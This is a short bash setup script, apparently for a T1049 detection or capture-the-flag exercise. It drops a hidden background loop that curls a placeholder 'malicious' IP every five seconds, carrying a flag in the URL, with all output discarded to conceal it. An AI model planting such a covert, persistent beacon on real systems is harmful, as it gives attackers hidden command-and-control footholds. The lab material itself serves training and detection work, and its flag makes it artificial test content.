#!/bin/bash
# T1049 Setup Script (Linux)
# Simulating a persistent outbound C2 connection loop
cat << 'EOF' > /tmp/c2_beacon.sh
#!/bin/bash
while true; do
  # Simulate a beacon to a malicious IP, discarding output to hide it
  curl -s --connect-timeout 2 http://198.51.100.44/beacon?id=flag{active_c2_connection_1049} > /dev/null 2>&1
  sleep 5
done
EOF
chmod +x /tmp/c2_beacon.sh
nohup /tmp/c2_beacon.sh > /dev/null 2>&1 &
echo "T1049 Setup Complete."